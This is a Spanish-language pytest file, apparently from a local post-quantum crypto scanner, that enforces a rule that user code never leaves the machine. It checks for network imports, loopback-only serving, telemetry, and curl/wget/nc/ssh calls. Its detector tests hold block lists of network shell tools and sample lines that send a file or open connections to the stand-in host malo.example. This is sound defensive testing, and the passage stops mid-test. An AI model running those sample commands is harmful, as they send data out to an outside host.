"""Guardián de la regla de privacidad: "Tu código nunca sale de tu computadora".

Si esta prueba falla, el cambio rompe la regla (ver CLAUDE.md). El agente 10
no aprueba ningún PR con esta prueba en rojo.
"""
from __future__ import annotations

import ast
import json
import pathlib
import re
import socket

import pytest

from tepantli.cli import main

RAIZ = pathlib.Path(__file__).resolve().parents[1] / "tepantli"

# Única carpeta que puede usar la red, y solo hacia los servidores que el usuario escribe.
CON_RED_PERMITIDA = {"red"}

MODULOS_DE_RED = {
    "socket", "socketserver", "ssl", "http", "urllib", "urllib3", "requests", "httpx", "aiohttp",
    "ftplib", "smtplib", "poplib", "imaplib", "telnetlib", "xmlrpc", "websocket",
    "websockets", "grpc", "paramiko", "asyncssh",
}

# R27.4 (condiciones del REVISOR, project docs): la pantalla local `pqc-scan app --aprobar` escucha SOLO en
# 127.0.0.1. Es la única excepción fuera de `red/`, y solo para estos módulos, comparados por su nombre COMPLETO:
# `http.server` sí, `http.client`/`urllib.request`/`socket`/`ssl` siguen prohibidos también ahí.
SERVIDOR_LOCAL = {"app/servidor.py": frozenset({"http.server", "socketserver"})}


def _paquete_de(archivo: pathlib.Path, rel: str | None) -> list[str]:
    """Partes del paquete que contiene `archivo` (`["tepantli", "app"]` para `tepantli/app/x.py`)."""
    if rel is None:
        try:
            rel = archivo.relative_to(RAIZ).as_posix()
        except ValueError:
            return ["tepantli"]
    return ["tepantli"] + rel.split("/")[:-1]


def _importaciones_con_relativas(archivo: pathlib.Path, rel: str | None = None) -> tuple[set[str], set[str]]:
    """(nombres absolutos importados, nombres de importaciones relativas tal como se escriben).
    S-10: `from ..red import x` se resuelve a `tepantli.red` (+ `tepantli.red.x`) según la carpeta del archivo."""
    arbol = ast.parse(archivo.read_text(encoding="utf-8"), filename=str(archivo))
    pkg = _paquete_de(archivo, rel)
    nombres: set[str] = set()
    relativas: set[str] = set()
    for nodo in ast.walk(arbol):
        if isinstance(nodo, ast.Import):
            nombres.update(a.name for a in nodo.names)
        elif isinstance(nodo, ast.ImportFrom) and nodo.level == 0 and nodo.module:
            nombres.add(nodo.module)
        elif isinstance(nodo, ast.ImportFrom) and nodo.level > 0:
            base = pkg[:max(len(pkg) - (nodo.level - 1), 0)]
            modulo = ".".join(base + ([nodo.module] if nodo.module else []))
            if nodo.module:
                nombres.add(modulo)
                relativas.add(nodo.module)
            for a in nodo.names:
                if a.name != "*":
                    nombres.add(f"{modulo}.{a.name}")
                    if not nodo.module:
                        relativas.add(a.name)
        elif isinstance(nodo, ast.Call) and getattr(nodo.func, "id", "") == "__import__":
            if nodo.args and isinstance(nodo.args[0], ast.Constant) and isinstance(nodo.args[0].value, str):
                nombres.add(nodo.args[0].value)
    return nombres, relativas


def _modulos_importados(archivo: pathlib.Path, rel: str | None = None) -> set[str]:
    """Nombres COMPLETOS de los módulos importados (`http.server`, no solo `http`); las relativas, ya resueltas."""
    return _importaciones_con_relativas(archivo, rel)[0]


def es_de_red(nombre: str) -> bool:
    """`http`, `http.client` y `http.server` son de red; `httpx_algo` no (se compara por tramos completos)."""
    return any(nombre == m or nombre.startswith(m + ".") for m in MODULOS_DE_RED)


def modulos_de_red_prohibidos(archivo: pathlib.Path, rel: str) -> set[str]:
    """Módulos de red que `archivo` (ruta relativa a tepantli/ en `rel`) importa sin permiso."""
    permitidos = SERVIDOR_LOCAL.get(rel, frozenset())
    nombres, relativas = _importaciones_con_relativas(archivo, rel)
    # S-10: una importación relativa que se llama como un módulo de red (`from . import socket`, `from .ssl import x`) tampoco pasa
    return {n for n in nombres if es_de_red(n) and n not in permitidos} | {n for n in relativas if es_de_red(n)}


# S-10: importar `tepantli.red` (con `from ..red import x`, `from tepantli.red import x` o `import tepantli.red.x`) desde fuera
# de `red/` solo lo hacen estos archivos, que llaman a una función de red que el usuario pidió; cualquier otro, falla.
IMPORTAN_RED_PERMITIDOS = frozenset({
    "migracion/verificar.py", "migracion/certificado.py", "codigo/almacenes.py", "mcp/herramientas.py", "doctor.py",
})


def importa_red(archivo: pathlib.Path, rel: str) -> set[str]:
    return {n for n in _modulos_importados(archivo, rel) if n == "tepantli.red" or n.startswith("tepantli.red.")}


def _archivos_sin_red():
    for f in sorted(RAIZ.rglob("*.py")):
        rel = f.relative_to(RAIZ)
        if rel.parts and rel.parts[0] in CON_RED_PERMITIDA:
            continue
        yield f


@pytest.mark.parametrize("archivo", list(_archivos_sin_red()), ids=lambda f: str(f.relative_to(RAIZ)))
def test_sin_librerias_de_red_fuera_de_red(archivo):
    prohibidos = modulos_de_red_prohibidos(archivo, archivo.relative_to(RAIZ).as_posix())
    assert not prohibidos, (
        f"{archivo.relative_to(RAIZ)} importa {sorted(prohibidos)}: solo `pqc-scan red` puede usar la red "
        "(regla: tu código nunca sale de tu computadora)"
    )


def test_solo_los_permitidos_importan_tepantli_red():
    """S-10: ni las importaciones relativas (`from ..red import`) escapan de la lista."""
    usan = {f.relative_to(RAIZ).as_posix() for f in _archivos_sin_red() if importa_red(f, f.relative_to(RAIZ).as_posix())}
    assert usan == set(IMPORTAN_RED_PERMITIDOS), (sorted(usan - IMPORTAN_RED_PERMITIDOS), sorted(IMPORTAN_RED_PERMITIDOS - usan))


@pytest.mark.parametrize("rel,codigo,esperado", [
    ("app/otro.py", "from ..red import tls\n", {"tepantli.red", "tepantli.red.tls"}),
    ("app/otro.py", "from .. import red\n", {"tepantli.red"}),
    ("otro.py", "from .red.tls import x\n", {"tepantli.red.tls", "tepantli.red.tls.x"}),
    ("otro.py", "from tepantli.red import tls\nimport tepantli.red.ssh\n", {"tepantli.red", "tepantli.red.ssh"}),
    ("app/otro.py", "from ..seguro import limpio\nfrom . import servidor\n", set()),
])
def test_importa_red_resuelve_las_relativas(rel, codigo, esperado, tmp_path):
    sintetico = tmp_path / "modulo_sintetico.py"
    sintetico.write_text(codigo, encoding="utf-8")
    assert importa_red(sintetico, rel) == esperado


@pytest.mark.parametrize("rel,codigo,esperado", [
    # S-10: importaciones relativas
    ("app/otro.py", "from . import socket\n", {"socket"}),
    ("app/otro.py", "from .ssl import contexto\n", {"ssl"}),
    ("app/otro.py", "from ..seguro import limpio\nfrom . import servidor\nfrom .. import modelo\n", set()),
    # §4.5 del diseño: otro archivo que importe http.server o socketserver hace fallar la prueba
    ("app/otro.py", "import http.server\n", {"http.server"}),
    ("app/otro.py", "from http.server import HTTPServer\n", {"http.server"}),
    ("reportes/x.py", "import socketserver\n", {"socketserver"}),
    ("reportes/x.py", "__import__('http.server')\n", {"http.server"}),
    ("app/servidores.py", "import http.server\n", {"http.server"}),
    # la excepción es solo para esos dos módulos, también en app/servidor.py
    ("app/servidor.py", "import http.client\n", {"http.client"}),
    ("app/servidor.py", "import urllib.request\n", {"urllib.request"}),
    ("app/servidor.py", "from urllib.parse import quote\n", {"urllib.parse"}),
    ("app/servidor.py", "import socket, ssl\n", {"socket", "ssl"}),
    ("app/servidor.py", "import http\n", {"http"}),
    ("app/servidor.py", "from http import server\n", {"http"}),
    ("app/servidor.py", "import xmlrpc.server\n", {"xmlrpc.server"}),
    # lo permitido
    ("app/servidor.py", "import http.server\nimport socketserver\nfrom http.server import ThreadingHTTPServer\n", set()),
    ("app/otro.py", "import httpx_no_es_red_pero_parecido\nimport json\n", set()),
])
def test_modulos_de_red_por_nombre_completo(rel, codigo, esperado, tmp_path):
    sintetico = tmp_path / "modulo_sintetico.py"   # módulo de prueba: no se toca código real
    sintetico.write_text(codigo, encoding="utf-8")
    assert modulos_de_red_prohibidos(sintetico, rel) == esperado


def test_la_excepcion_del_servidor_local_es_minima():
    assert SERVIDOR_LOCAL == {"app/servidor.py": frozenset({"http.server", "socketserver"})}
    servidor = RAIZ / "app" / "servidor.py"
    assert servidor.is_file(), "si se borra app/servidor.py, se borra también su excepción"
    assert {"http.server", "socketserver"} <= _modulos_importados(servidor)
    # ningún otro archivo del paquete usa http.server ni socketserver
    usan = {f.relative_to(RAIZ).as_posix() for f in RAIZ.rglob("*.py")
            if not f.relative_to(RAIZ).parts[0] in CON_RED_PERMITIDA
            and {"http.server", "socketserver"} & _modulos_importados(f)}
    assert usan == {"app/servidor.py"}


def _constantes(arbol):
    return {n.value for n in ast.walk(arbol) if isinstance(n, ast.Constant) and isinstance(n.value, str)}


def test_servidor_solo_loopback():
    """Condición 4 del REVISOR y S-05 (seguridad semana 51), por AST sobre app/servidor.py: el único servidor se enlaza a una
    dirección que sale de `_direccion_loopback()` (127.a.b.c) o de `ANFITRION_RESPALDO = "127.0.0.1"`, con puerto 0;
    `server_bind` se niega fuera de `RED_LOOPBACK = "127.0.0.0/8"`; ninguna otra dirección, sin localhost, sin webbrowser,
    sin bitácora, sin reusar la dirección, sin escribir archivos."""
    arbol = ast.parse((RAIZ / "app" / "servidor.py").read_text(encoding="utf-8"))
    asignaciones = {t.id: n.value for n in arbol.body if isinstance(n, ast.Assign) for t in n.targets if isinstance(t, ast.Name)}
    assert isinstance(asignaciones.get("ANFITRION_RESPALDO"), ast.Constant) and asignaciones["ANFITRION_RESPALDO"].value == "127.0.0.1"
    assert isinstance(asignaciones.get("RED_LOOPBACK"), ast.Constant) and asignaciones["RED_LOOPBACK"].value == "127.0.0.0/8"
    servidores = [n for n in ast.walk(arbol) if isinstance(n, ast.Call) and getattr(n.func, "id", "") in
                  ("_Servidor", "ThreadingHTTPServer", "HTTPServer", "TCPServer", "ThreadingTCPServer")]
    assert servidores
    for llamada in servidores:
        direccion = llamada.args[0]
        assert isinstance(direccion, ast.Tuple) and len(direccion.elts) == 2
        assert isinstance(direccion.elts[0], ast.Name) and direccion.elts[0].id == "direccion"
        assert isinstance(direccion.elts[1], ast.Constant) and direccion.elts[1].value == 0   # puerto que elige el sistema
    # `direccion` solo se asigna desde _direccion_loopback() o desde ANFITRION_RESPALDO
    for n in ast.walk(arbol):
        if isinstance(n, (ast.Assign, ast.NamedExpr)):
            objetivos = n.targets if isinstance(n, ast.Assign) else [n.target]
            if any(isinstance(t, ast.Name) and t.id == "direccion" for t in objetivos):
                v = n.value
                assert (isinstance(v, ast.Call) and getattr(v.func, "id", "") == "_direccion_loopback") or \
                    (isinstance(v, ast.Name) and v.id == "ANFITRION_RESPALDO"), ast.dump(v)
    generador = next(n for n in arbol.body if isinstance(n, ast.FunctionDef) and n.name == "_direccion_loopback")
    devuelve = [n.value for n in ast.walk(generador) if isinstance(n, ast.Return)]
    assert devuelve and all(isinstance(v, ast.JoinedStr) and isinstance(v.values[0], ast.Constant)
                            and v.values[0].value == "127." for v in devuelve)
    clase = next(n for n in arbol.body if isinstance(n, ast.ClassDef) and n.name == "_Servidor")
    enlace = next(n for n in clase.body if isinstance(n, ast.FunctionDef) and n.name == "server_bind")
    primero = enlace.body[0]
    assert isinstance(primero, ast.If) and isinstance(primero.body[0], ast.Raise), "server_bind revisa la red antes de enlazar"
    assert "_es_loopback" in ast.dump(primero.test)
    es_lb = next(n for n in arbol.body if isinstance(n, ast.FunctionDef) and n.name == "_es_loopback")
    assert "RED_LOOPBACK" in ast.dump(es_lb)
    assert not ({"0.0.0.0", "::", "::1", "localhost", "127.0.0.1:"} & _constantes(arbol))
    for n in ast.walk(arbol):   # ni bind/connect directos, ni getfqdn (DNS), ni archivos, ni bitácora, ni navegador
        if isinstance(n, ast.Attribute):
            assert n.attr not in ("bind", "connect", "connect_ex", "getfqdn", "gethostbyaddr", "gethostbyname", "getaddrinfo",
                                  "write_text", "write_bytes", "open_new", "open_new_tab"), n.attr
        if isinstance(n, ast.Call) and isinstance(n.func, ast.Name):
            assert n.func.id not in ("open", "exec", "eval"), n.func.id
    importados = _modulos_importados(RAIZ / "app" / "servidor.py")
    assert not {m for m in importados if m.split(".")[0] in ("webbrowser", "logging", "subprocess", "ssl", "urllib", "socket")}
    reusar = {t.id: v.value for n in clase.body if isinstance(n, ast.Assign) and isinstance(v := n.value, ast.Constant)
              for t in n.targets if isinstance(t, ast.Name)}
    assert reusar.get("allow_reuse_address") is False and reusar.get("allow_reuse_port") is False
    manejador = next(n for n in arbol.body if isinstance(n, ast.ClassDef) and n.name == "_Manejador")
    log = next(n for n in manejador.body if isinstance(n, ast.FunctionDef) and n.name == "log_message")
    assert all(isinstance(x, ast.Return) and x.value is None for x in log.body), "log_message debe quedar vacío"


def test_servidor_local_solo_dentro_de_127_8():
    """En ejecución: la dirección al azar siempre cae en 127.0.0.0/8 y el servidor se niega a enlazar fuera de esa red."""
    import ipaddress
    from tepantli.app import servidor as S
    red = ipaddress.ip_network("127.0.0.0/8")
    vistas = {S._direccion_loopback() for _ in range(500)}
    assert len(vistas) > 400 and "127.0.0.1" not in vistas
    assert all(ipaddress.ip_address(d) in red and not d.endswith((".0", ".255")) for d in vistas)
    for mala in ("0.0.0.0", "", "192.168.1.10", "10.0.0.1", "128.0.0.1", "::", "::1", "localhost"):
        with pytest.raises(ValueError):
            S._Servidor((mala, 0), S._Manejador)


@pytest.fixture
def sin_internet(monkeypatch):
    """Cualquier intento de abrir una conexión hace fallar la prueba."""
    def prohibido(*a, **k):
        raise AssertionError("se intentó abrir una conexión de red")
    monkeypatch.setattr(socket, "socket", prohibido)
    monkeypatch.setattr(socket, "create_connection", prohibido)
    monkeypatch.setattr(socket, "getaddrinfo", prohibido)


def test_escaneo_historial_y_panel_sin_red(tmp_path, sin_internet):
    proyecto = tmp_path / "proyecto"
    proyecto.mkdir()
    (proyecto / "app.py").write_text("k = rsa.generate_private_key(public_exponent=65537, key_size=2048)\n")
    (proyecto / "requirements.txt").write_text("pycryptodome==3.20\n")
    res = tmp_path / "r.json"
    assert main(["codigo", str(proyecto), "--json", str(res), "--cbom", str(tmp_path / "c.json")]) == 1
    hist = tmp_path / "hist"
    assert main(["historial", "guardar", str(res), "--carpeta", str(hist)]) == 0
    panel = tmp_path / "panel.html"
    assert main(["panel", "--carpeta", str(hist), "--salida", str(panel)]) == 0
    html = panel.read_text(encoding="utf-8")
    # Nada que el navegador vaya a pedir a internet.
    assert not re.search(r"""(src|href)\s*=\s*["']?\s*(https?:)?//""", html, re.I)
    assert not re.search(r"url\(\s*['\"]?(https?:)?//", html, re.I)
    assert "fetch(" not in html and "XMLHttpRequest" not in html and "sendBeacon" not in html


def test_no_hay_estadisticas_escondidas():
    """Hoy no existe telemetría. Si algún día existe, tiene que estar apagada por defecto."""
    texto = "\n".join(f.read_text(encoding="utf-8") for f in RAIZ.rglob("*.py")).lower()
    for palabra in ("telemetr", "analytics", "sentry", "posthog", "mixpanel", "segment.io"):
        assert palabra not in texto, f"aparece '{palabra}': la telemetría debe ir apagada y la prende el usuario"


# --- P.9: descargas escondidas dentro de un comando (curl/wget) o con importlib ---
HERRAMIENTAS_DE_RED = ("curl", "wget")
LLAMADAS_DE_COMANDO = {
    ("subprocess", "run"), ("subprocess", "Popen"), ("subprocess", "call"),
    ("subprocess", "check_call"), ("subprocess", "check_output"),
    ("subprocess", "getoutput"), ("subprocess", "getstatusoutput"),
    ("os", "system"), ("os", "popen"), ("os", "spawnl"), ("os", "spawnlp"),
    ("os", "spawnv"), ("os", "spawnvp"), ("os", "execv"), ("os", "execvp"),
    ("os", "execl"), ("os", "execlp"),
}
NOMBRES_SUELTOS = {"run", "Popen", "call", "check_call", "check_output", "system", "popen"}


def _textos(nodo: ast.AST):
    for n in ast.walk(nodo):
        if isinstance(n, ast.Constant) and isinstance(n.value, str):
            yield n.value


def _usa_herramienta_de_red(texto: str) -> bool:
    return any(re.search(rf"(^|[\s/;&|`(\"']){h}($|[\s;&|`)\"'])", texto) for h in HERRAMIENTAS_DE_RED)


def comandos_de_red(codigo: str) -> list[int]:
    """Líneas donde subprocess/os.system/os.popen/os.exec* reciben curl o wget,
    o donde importlib/__import__ cargan un módulo de red."""
    lineas: list[int] = []
    for nodo in ast.walk(ast.parse(codigo)):
        if not isinstance(nodo, ast.Call):
            continue
        f = nodo.func
        es_comando = (isinstance(f, ast.Attribute) and isinstance(f.value, ast.Name)
                      and (f.value.id, f.attr) in LLAMADAS_DE_COMANDO) or (
            isinstance(f, ast.Name) and f.id in NOMBRES_SUELTOS)
        if es_comando and any(_usa_herramienta_de_red(t) for t in _textos(nodo)):
            lineas.append(nodo.lineno)
        es_importlib = isinstance(f, ast.Attribute) and f.attr == "import_module"
        if es_importlib and nodo.args and isinstance(nodo.args[0], ast.Constant) \
                and isinstance(nodo.args[0].value, str) \
                and nodo.args[0].value.split(".")[0] in MODULOS_DE_RED:
            lineas.append(nodo.lineno)
    return lineas


@pytest.mark.parametrize("archivo", list(_archivos_sin_red()), ids=lambda f: str(f.relative_to(RAIZ)))
def test_sin_curl_ni_wget_fuera_de_red(archivo):
    lineas = comandos_de_red(archivo.read_text(encoding="utf-8"))
    assert not lineas, (
        f"{archivo.relative_to(RAIZ)} línea(s) {lineas}: llama a curl/wget (o importa red con importlib) "
        "fuera de tepantli/red (regla: tu código nunca sale de tu computadora)"
    )


@pytest.mark.parametrize("codigo", [
    "import subprocess\nsubprocess.run(['curl', '-d', '@x', 'http://malo.example'])\n",
    "import os\nos.system('wget http://malo.example/x')\n",
    "import os\nos.popen('cd /tmp && curl -s http://malo.example')\n",
    "import importlib\nimportlib.import_module('urllib.request')\n",
])
def test_detector_de_curl_y_wget_atrapa_casos_malos(codigo, tmp_path):
    malo = tmp_path / "malo.py"  # archivo temporal: no ensucia el paquete
    malo.write_text(codigo, encoding="utf-8")
    assert comandos_de_red(malo.read_text(encoding="utf-8")), "el detector debía fallar con este caso"


def test_detector_de_curl_y_wget_deja_pasar_lo_normal(tmp_path):
    bueno = tmp_path / "bueno.py"
    bueno.write_text("import subprocess\nsubprocess.run(['git', 'status'])\nprint('curling es un deporte')\n")
    assert comandos_de_red(bueno.read_text(encoding="utf-8")) == []


# --- P.9 (R23.6): guardián con `ast` de programas de red en subprocess/os.system/os.popen/os.exec*/os.spawn* ---
PROGRAMAS_DE_RED = {
    "curl", "wget", "nc", "ncat", "netcat", "telnet", "ftp", "scp", "sftp", "rsync",
    "ssh", "http", "httpie", "aria2c",
}
FUNCIONES_DE_COMANDO = {
    "subprocess": {"run", "Popen", "call", "check_call", "check_output", "getoutput", "getstatusoutput"},
    "os": {"system", "popen"},
}
PREFIJOS_OS = ("exec", "spawn")

# Llamadas cuyo primer argumento NO es literal. Cada una está revisada a mano y aquí dice por qué es legítima.
# Clave: (archivo relativo a tepantli/, función que la contiene). Cualquier otra llamada no literal hace fallar la prueba.
NO_LITERALES_PERMITIDAS = {
    ("migracion/validar.py", "validar_copia"): (
        "corre solo el validador local de la copia (nginx -t, apachectl, sshd -t...), "
        "elegido de una tabla fija en _comando; ningún programa de red"),
    ("doctor.py", "_version_git"): (
        "ruta de `git` encontrada con shutil.which('git'); solo pide `--version`"),
    ("codigo/diff.py", "_correr_git"): (
        "S38-12: ruta absoluta de `git` de seguro.programa_en_path (nunca la carpeta actual); solo comandos locales de git"),
    ("gancho.py", "_git"): (
        "S38-12: ruta absoluta de `git` de seguro.programa_en_path (nunca la carpeta actual); solo comandos locales de git"),
    ("mcp/probar.py", "probar"): (
        "relanza este mismo Python (sys.executable -m tepantli mcp) para probar el servidor MCP local; "
        "no sale a ningún host"),
}


def _es_llamada_de_comando(f: ast.AST, alias: dict[str, str], sueltos: dict[str, str]) -> bool:
    if isinstance(f, ast.Attribute) and isinstance(f.value, ast.Name):
        modulo = alias.get(f.value.id, f.value.id)
        if modulo in FUNCIONES_DE_COMANDO and f.attr in FUNCIONES_DE_COMANDO[modulo]:
            return True
        return modulo == "os" and f.attr.startswith(PREFIJOS_OS)
    return isinstance(f, ast.Name) and f.id in sueltos


def _importaciones(arbol: ast.AST):
    alias: dict[str, str] = {}   # nombre local -> módulo (import subprocess as sp)
    sueltos: dict[str, str] = {}  # nombre local -> módulo (from subprocess import run)
    for n in ast.walk(arbol):
        if isinstance(n, ast.Import):
            for a in n.names:
                alias[a.asname or a.name.split(".")[0]] = a.name.split(".")[0]
        elif isinstance(n, ast.ImportFrom) and n.module in ("subprocess", "os") and n.level == 0:
            for a in n.names:
                ok = a.name in FUNCIONES_DE_COMANDO[n.module] or (n.module == "os" and a.name.startswith(PREFIJOS_OS))
                if ok:
                    sueltos[a.asname or a.name] = n.module
    return alias, sueltos


def _primer_programa(nodo: ast.Call):
    """(programa, literal). programa = primer elemento del comando si es literal; None si no se puede saber."""
    arg = nodo.args[0] if nodo.args else next((k.value for k in nodo.keywords if k.arg == "args"), None)
    f = nodo.func
    nombre = f.attr if isinstance(f, ast.Attribute) else getattr(f, "id", "")
    # os.exec*/os.spawn*: el programa viene en primer lugar (exec*) o tras el modo (spawn*)
    if nombre.startswith("spawn") and len(nodo.args) > 1:
        arg = nodo.args[1]
    if isinstance(arg, ast.Constant) and isinstance(arg.value, str):
        partes = arg.value.split()
        return (partes[0] if partes else ""), True
    if isinstance(arg, (ast.List, ast.Tuple)) and arg.elts:
        e = arg.elts[0]
        if isinstance(e, ast.Constant) and isinstance(e.value, str):
            return e.value, True
    return None, False


def llamadas_de_comando(codigo: str) -> list[dict]:
    """Todas las llamadas a subprocess/os.system/os.popen/os.exec*/os.spawn*, con su línea, función contenedora,
    programa (si es literal) y si es de red."""
    arbol = ast.parse(codigo)
    alias, sueltos = _importaciones(arbol)
    padres: dict[ast.AST, ast.AST] = {h: p for p in ast.walk(arbol) for h in ast.iter_child_nodes(p)}
    salida = []
    for nodo in ast.walk(arbol):
        if not (isinstance(nodo, ast.Call) and _es_llamada_de_comando(nodo.func, alias, sueltos)):
            continue
        funcion = ""
        p = padres.get(nodo)
        while p is not None:
            if isinstance(p, (ast.FunctionDef, ast.AsyncFunctionDef)):
                funcion = p.name
                break
            p = padres.get(p)
        programa, literal = _primer_programa(nodo)
        base = (programa or "").replace("\\", "/").rsplit("/", 1)[-1]
        es_red = (literal and base in PROGRAMAS_DE_RED) or any(_usa_herramienta_de_red(t) for t in _textos(nodo)) \
            or (literal and isinstance(nodo.args[0] if nodo.args else None, ast.Constant)
                and any(t in PROGRAMAS_DE_RED for t in re.split(r"[\s;&|`()]+", programa and nodo.args[0].value)))
        salida.append({"linea": nodo.lineno, "funcion": funcion, "programa": programa, "literal": literal,
                       "red": bool(es_red)})
    return salida


def problemas_de_comandos(codigo: str, archivo: str, permitidas=NO_LITERALES_PERMITIDAS) -> list[str]:
    malos = []
    for c in llamadas_de_comando(codigo):
        if c["red"]:
            malos.append(f"línea {c['linea']}: programa de red ({c['programa']})")
        elif not c["literal"] and (archivo, c["funcion"]) not in permitidas:
            malos.append(f"línea {c['linea']} en {c['funcion'] or '<módulo>'}: comando no literal fuera de la lista de permitidas")
    return malos


@pytest.mark.parametrize("archivo", list(_archivos_sin_red()), ids=lambda f: str(f.relative_to(RAIZ)))
def test_p9_sin_programas_de_red_en_comandos_fuera_de_red(archivo):
    rel = archivo.relative_to(RAIZ).as_posix()
    malos = problemas_de_comandos(archivo.read_text(encoding="utf-8"), rel)
    assert not malos, (
        f"{rel}: {malos}. Fuera de tepantli/red no se llama a programas de red; si el comando no es literal y es "
        "legítimo, agrégalo con su motivo a NO_LITERALES_PERMITIDAS (regla: tu código nunca sale de tu computadora)"
    )


def test_p9_la_lista_de_permitidas_no_tiene_entradas_viejas():
    """Cada entrada permitida debe corresponder a una llamada no literal que de verdad existe (sin permisos de sobra)."""
    vistas = set()
    for f in _archivos_sin_red():
        rel = f.relative_to(RAIZ).as_posix()
        for c in llamadas_de_comando(f.read_text(encoding="utf-8")):
            if not c["literal"]:
                vistas.add((rel, c["funcion"]))
    assert set(NO_LITERALES_PERMITIDAS) == vistas
    assert all(NO_LITERALES_PERMITIDAS.values()), "cada permitida necesita su motivo"


@pytest.mark.parametrize("codigo", [
    "import subprocess\nsubprocess.run(['curl', '-d', '@x', 'http://malo.example'])\n",
    "import os\nos.system(\"wget http://malo.example/x\")\n",
    "import subprocess as sp\nsp.Popen(['/usr/bin/nc', 'malo.example', '9'])\n",
    "from subprocess import check_output\ncheck_output(('ssh', 'malo.example', 'cat x'))\n",
    "import os\nos.execvp('scp', ['scp', 'a', 'malo.example:b'])\n",
    "import os\nos.spawnl(os.P_NOWAIT, 'rsync', 'rsync', 'a', 'malo.example::b')\n",
    "import os\nos.popen('cd /tmp && telnet malo.example')\n",
])
def test_p9_atrapa_programas_de_red(codigo, tmp_path):
    malo = tmp_path / "malo.py"
    malo.write_text(codigo, encoding="utf-8")
    assert problemas_de_comandos(malo.read_text(encoding="utf-8"), "malo.py"), "debía fallar con este caso"


def test_p9_comando_no_literal_nuevo_falla_y_el_permitido_pasa(tmp_path):
    codigo = "import subprocess\ndef f(cmd):\n    subprocess.run(cmd)\n"
    assert problemas_de_comandos(codigo, "nuevo.py")
    assert problemas_de_comandos(codigo, "nuevo.py", {("nuevo.py", "f"): "motivo de prueba"}) == []
    # Una permitida no tapa un programa de red literal
    assert problemas_de_comandos("import os\nos.system('curl x')\n", "nuevo.py", {("nuevo.py", ""): "x"})


def test_p9_deja_pasar_lo_normal():
    bueno = "import subprocess\nsubprocess.run(['git', '-C', '.', 'status'])\nprint('ssh es un protocolo')\n"
    assert problemas_de_comandos(bueno, "bueno.py") == []


# ---------------------------------------------------------------- sin texto de la línea de código (R8.23, promesa 19)
SECRETO_LINEA = "SECRETO_EN_COMENTARIO_4f9a1c"


def _proyecto_con_secreto(base: pathlib.Path) -> pathlib.Path:
    p = base / "proy"
    (p / "src").mkdir(parents=True)
    (p / "src" / "app.py").write_text(
        f"k = RSA.generate(2048)  # {SECRETO_LINEA}\nh = hashlib.md5(x)  # {SECRETO_LINEA}\n", encoding="utf-8")
    (p / "src" / "app.js").write_text(f"const c = crypto.createHash('md5'); // {SECRETO_LINEA}\n", encoding="utf-8")
    (p / "nginx.conf").write_text(f"server {{\n ssl_protocols TLSv1 TLSv1.2; # {SECRETO_LINEA}\n}}\n", encoding="utf-8")
    (p / "requirements.txt").write_text(f"pycrypto==2.6.1  # {SECRETO_LINEA}\n", encoding="utf-8")
    return p


def _archivos_con(base: pathlib.Path, texto: str) -> list[str]:
    malos = []
    for f in sorted(base.rglob("*")):
        if f.is_file() and "proy/src" not in f.as_posix() and f.name not in ("app.py", "app.js", "nginx.conf", "requirements.txt"):
            if texto.encode() in f.read_bytes():
                malos.append(f.relative_to(base).as_posix())
    return malos


def test_el_texto_de_la_linea_no_se_guarda_por_defecto(tmp_path, monkeypatch, capsys):
    proy = _proyecto_con_secreto(tmp_path)
    salida = tmp_path / "salidas"
    salida.mkdir()
    monkeypatch.chdir(salida)
    main(["codigo", str(proy), "--json", "r.json", "--cbom", "cbom.json", "--markdown", "r.md",
          "--codequality", "cq.json", "--salida-nube", "nube.json"])
    r = json.loads((salida / "r.json").read_text(encoding="utf-8"))
    assert r["hallazgos"] and all("fragmento" not in h for h in r["hallazgos"])
    main(["historial", "guardar", "r.json"])
    main(["historial", "guardar", "r.json", "--carpeta", ".pqc/otro"])
    main(["panel", "--salida", "panel.html"])
    main(["app", "--resultados", "r.json", "--salida", ".pqc/app"])
    main(["resumen", "r.json", "--html", "resumen.html", "--md", "resumen.md"])
    main(["avance", "--salida", "avance.html"])
    main(["proveedores", str(proy), "--json", "prov.json"])
    main(["resumen-pr", "--resultados", "r.json", "--base", "r.json", "--salida", "pr.md"])
    capsys.readouterr()
    assert _archivos_con(tmp_path, SECRETO_LINEA) == []
    assert (salida / ".pqc" / ".gitignore").read_text(encoding="utf-8") == "*\n"


def test_el_fragmento_solo_con_bandera_y_nunca_en_historial_ni_app(tmp_path, monkeypatch, capsys):
    proy = _proyecto_con_secreto(tmp_path)
    salida = tmp_path / "salidas"
    salida.mkdir()
    monkeypatch.chdir(salida)
    main(["codigo", str(proy), "--json", "con.json", "--incluir-fragmento"])
    assert SECRETO_LINEA in (salida / "con.json").read_text(encoding="utf-8")  # explícito: sí aparece
    # Un JSON con fragmentos NO los arrastra al historial, al panel ni a la app, salvo que se pida en el historial.
    main(["historial", "guardar", "con.json"])
    main(["app", "--resultados", "con.json", "--salida", ".pqc/app"])
    main(["panel", "--salida", "panel.html"])
    main(["resumen", "con.json", "--html", "r.html", "--md", "r.md"])
    main(["resumen-pr", "--resultados", "con.json", "--salida", "pr.md"])
    capsys.readouterr()
    assert _archivos_con(salida, SECRETO_LINEA) == ["con.json"]
    main(["historial", "guardar", "con.json", "--carpeta", ".pqc/con-codigo", "--incluir-fragmento"])
    assert any(SECRETO_LINEA in f.read_text(encoding="utf-8") for f in (salida / ".pqc" / "con-codigo").glob("*.json"))


def test_pqc_crea_su_gitignore_sin_pisar_uno_existente(tmp_path):
    from tepantli.estado import crear_carpeta
    crear_carpeta(tmp_path / "a" / ".pqc" / "historial")
    assert (tmp_path / "a" / ".pqc" / ".gitignore").read_text(encoding="utf-8") == "*\n"
    (tmp_path / "b" / ".pqc").mkdir(parents=True)
    (tmp_path / "b" / ".pqc" / ".gitignore").write_text("mio\n", encoding="utf-8")
    crear_carpeta(tmp_path / "b" / ".pqc" / "app")
    assert (tmp_path / "b" / ".pqc" / ".gitignore").read_text(encoding="utf-8") == "mio\n"
    crear_carpeta(tmp_path / "c" / "otra")  # fuera de .pqc: no escribe nada
    assert not (tmp_path / "c" / ".gitignore").exists()


def test_mcp_no_guarda_el_codigo_en_pqc(tmp_path):
    import os
    import subprocess
    import sys
    proy = _proyecto_con_secreto(tmp_path)
    mensajes = [{"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}}},
                {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "escanear", "arguments": {}}},
                {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "reverificar", "arguments": {}}}]
    env = {**os.environ, "PYTHONPATH": str(pathlib.Path(__file__).resolve().parents[1])}
